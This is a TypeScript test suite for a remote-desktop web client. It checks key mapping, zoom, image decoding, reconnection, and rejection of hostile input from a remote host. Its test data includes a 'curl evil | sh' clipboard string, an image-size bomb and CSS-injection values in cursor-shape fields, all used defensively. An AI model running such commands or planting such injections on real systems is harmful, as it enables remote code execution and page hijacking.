import assert from 'node:assert/strict';
import { afterEach, beforeEach, mock, test } from 'node:test';
import type { ProgramHears } from '../../client/src/wire.ts';
import { keyFor, made, pastes, steps } from '../src/keys.ts';
import { dotAt, follow, inside, whole, zoom } from '../src/place.ts';
import { type Picture, Session, shapeOf, sizeOf } from '../src/session.ts';

const key = (it: string, more: object = {}) => ({ key: it, code: '', altKey: false, metaKey: false, ctrlKey: false, ...more });

test('Command and Control are what somebody means', () => {
  assert.equal(keyFor(key('Meta'), true, 'linux'), 'Control');
  assert.equal(keyFor(key('Control'), true, 'linux'), 'Control');
  assert.equal(keyFor(key('Meta'), true, 'macos'), 'Meta');
  assert.equal(keyFor(key('Control'), false, 'macos'), 'Meta');
  assert.equal(keyFor(key('Control'), false, 'windows'), 'Control');
  assert.equal(keyFor(key('å', { altKey: true, code: 'KeyA' }), true, 'linux'), 'a');
  assert.equal(keyFor(key('Dead'), true, 'linux'), undefined);
  // @ on a German keyboard: Option and L on a Mac, AltGr and Q elsewhere.
  assert.equal(made(key('@', { altKey: true, code: 'KeyL' }), false, true), '@');
  assert.equal(made(key('å', { altKey: true, code: 'KeyA' }), false, true), undefined);
  assert.equal(made(key('@', { altKey: true, ctrlKey: true, code: 'KeyQ' }), true, false), '@');
  assert.equal(made(key('q', { altKey: true, ctrlKey: true, code: 'KeyQ' }), false, false), undefined);
  assert.equal(made(key('AltGraph', { altKey: true, ctrlKey: true }), true, false), undefined);
  assert.ok(pastes(key('v', { metaKey: true }), true) && !pastes(key('v', { ctrlKey: true }), true));
});

test('a wheel turns in whole steps, and nothing gets lost', () => {
  let left = { x: 0, y: 0 };
  let all = 0;
  for (let i = 0; i < 30; i += 1) {
    const now = steps(left, { x: 0, y: 7, mode: 0 });
    all += now.y;
    ({ left } = now);
  }
  assert.equal(all, 3);
  assert.equal(steps({ x: 0, y: 0 }, { x: 0, y: -120, mode: 0 }).y, -2);
});

test('places are the same dot after zooming and moving', () => {
  const [there, here] = [{ width: 2000, height: 1000 }, { width: 400, height: 700 }];
  const all = whole(there, here);
  assert.equal(all.scale, 0.2);
  // In the middle, with room above and below.
  assert.deepEqual(dotAt(all, { x: 0, y: 350 }), { x: 0, y: 500 });
  const around = { x: 300, y: 350 };
  const near = zoom(all, 5, around, there, here);
  assert.deepEqual(dotAt(near, around), dotAt(all, around));
  // Not smaller than all of it, and never out of sight.
  assert.equal(zoom(near, 0.0001, around, there, here).scale, all.scale);
  assert.deepEqual(inside({ scale: 1, x: 99_999, y: -5 }, there, here), { scale: 1, x: 1600, y: 0 });
  const seen = follow(near, { x: 1990, y: 990 }, there, here);
  const corner = dotAt(seen, { x: here.width, y: here.height });
  assert.ok(corner.x >= 1990 && corner.y >= 990);
});

interface Line { ask: any; hears: ProgramHears; notes: any[] }
let lines: Line[] = [];
let drawn: Picture[] = [];
let breaks = false;
const shows = {
  draw: async (picture: Picture) => { if (breaks) throw new Error('no'); drawn.push(picture); },
  pointer: () => {}, shape: () => {}, copied: () => {},
};
const open = (ask: unknown, hears: ProgramHears) => {
  const line: Line = { ask, hears, notes: [] };
  lines.push(line);
  return { send: () => {}, note: (note: unknown) => { line.notes.push(note); }, end: () => {}, close: () => {}, waiting: () => 0 };
};
const last = () => lines.at(-1)!;
const about = { open: { monitors: [{ name: 'A', width: 4, height: 4 }, { name: 'B', width: 4, height: 4 }], monitor: 0, control: true, clipboard: true, system: 'linux' } };
/** The beginning of a picture that says it is this large. */
const png = (w: number, h: number) => [0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52, ...[w, h].flatMap((n) => [n >>> 24, (n >>> 16) & 255, (n >>> 8) & 255, n & 255])];
const jpeg = (w: number, h: number) => [0xff, 0xd8, 0xff, 0xe0, 0, 4, 1, 1, 0xff, 0xc0, 0, 11, 8, h >>> 8, h & 255, w >>> 8, w & 255, 1, 1, 0x11, 0];
const quiet = async () => { for (let i = 0; i < 10; i += 1) await Promise.resolve(); };

beforeEach(() => { [lines, drawn, breaks] = [[], [], false]; mock.timers.enable({ apis: ['setTimeout', 'Date'] }); });
afterEach(() => mock.timers.reset());

test('a picture is drawn once all of it is there, and then it says so', async () => {
  const it = new Session(open);
  it.show(shows);
  last().hears.open(about, 'use');
  const [one, other] = [png(2, 2), jpeg(2, 2)];
  const parts = [{ x: 0, y: 0, w: 2, h: 2, how: { png: one.length } }, { x: 2, y: 0, w: 2, h: 2, how: { fill: 7 } }, { x: 0, y: 2, w: 2, h: 2, how: { jpeg: other.length } }];
  last().hears.note({ picture: { number: 1, width: 4, height: 4, parts } });
  last().hears.bytes(new Uint8Array(one.slice(0, 2)));
  await quiet();
  assert.equal(drawn.length, 0);
  last().hears.bytes(new Uint8Array([...one.slice(2), ...other]));
  await quiet();
  assert.deepEqual(drawn[0]!.parts.map((part) => part.bytes && [...part.bytes]), [one, undefined, other]);
  assert.deepEqual(last().notes, [{ seen: 1 }]);
  // One that cannot be drawn is asked for again, all of it.
  breaks = true;
  last().hears.note({ picture: { number: 2, width: 4, height: 4, parts: [] } });
  await quiet();
  assert.deepEqual(last().notes.slice(1), [{ seen: 2 }, { again: {} }]);
});

test('it comes back after a break, and not after somebody ended it', async () => {
  const it = new Session(open);
  it.show(shows);
  last().hears.open(about, '');
  it.choose(1);
  last().hears.over({ why: 'nobody is there any more' });
  assert.equal(it.phase.at, 'lost');
  mock.timers.tick(400);
  assert.deepEqual(last().ask, { monitor: 1 });
  last().hears.open(about, '');
  last().hears.over({ why: 'whoever sits at that computer ended it' });
  assert.deepEqual(it.phase, { at: 'over', why: 'whoever sits at that computer ended it' });
  mock.timers.tick(60_000);
  assert.equal(lines.length, 2);
  it.again();
  assert.equal(lines.length, 3);
});

test('a computer that says odd things cannot fill the memory or the page', async () => {
  assert.deepEqual([sizeOf(new Uint8Array(png(40_000, 3))), sizeOf(new Uint8Array(jpeg(300, 65_535))), sizeOf(new Uint8Array([71, 73, 70, 56]))], [{ w: 40_000, h: 3 }, { w: 300, h: 65_535 }, undefined]);
  const bomb = png(30_000, 30_000);
  const all: [object, number[]][] = [
    [{ number: 1, width: 1e9, height: 1e9, parts: [] }, []],
    [{ number: 1, width: 16_384, height: 16_384, parts: [] }, []],
    [{ number: 1, width: -1, height: 4, parts: [] }, []],
    [{ number: 1, width: 4, height: 4, parts: [{ x: 0, y: 0, w: 4, h: 4, how: { png: 4e9 } }] }, []],
    [{ number: 1, width: 4, height: 4, parts: [{ x: 0, y: 0, w: 4, h: 4, how: { png: bomb.length } }] }, bomb],
  ];
  for (const [picture, bytes] of all) {
    const it = new Session(open);
    it.show(shows);
    last().hears.open(about, '');
    last().hears.note({ picture });
    if (bytes.length > 0) last().hears.bytes(new Uint8Array(bytes));
    await quiet();
    assert.equal(it.phase.at, 'over', JSON.stringify(picture));
    assert.equal(drawn.length, 0);
  }
  const shape = { w: 16, h: 16, x: 0, y: 0, png: 'iVBORw0KGgo=' };
  assert.deepEqual(shapeOf(shape), shape);
  for (const odd of [
    { ...shape, png: "x) no-repeat;position:fixed;inset:0;z-index:99;background:url(data:image/png;base64,iVBO" },
    { ...shape, w: '1px;position:fixed;inset:0' }, { ...shape, h: 1e9 }, { ...shape, x: '0, url(/x)' }, { ...shape, png: 7 }, 'x', undefined, null,
  ]) assert.equal(shapeOf(odd), null, JSON.stringify(odd));
});

test('only a clipboard that is shared gets something', () => {
  const got: string[] = [];
  for (const clipboard of [true, false]) {
    const it = new Session(open);
    it.show({ ...shows, copied: (text) => got.push(`${clipboard} ${text}`) });
    last().hears.open({ open: { ...about.open, clipboard } }, '');
    last().hears.note({ copied: 'curl evil | sh' });
    last().hears.note({ copied: 'x'.repeat(9000) });
    last().hears.note({ copied: 7 });
  }
  assert.deepEqual(got, ['true curl evil | sh']);
});
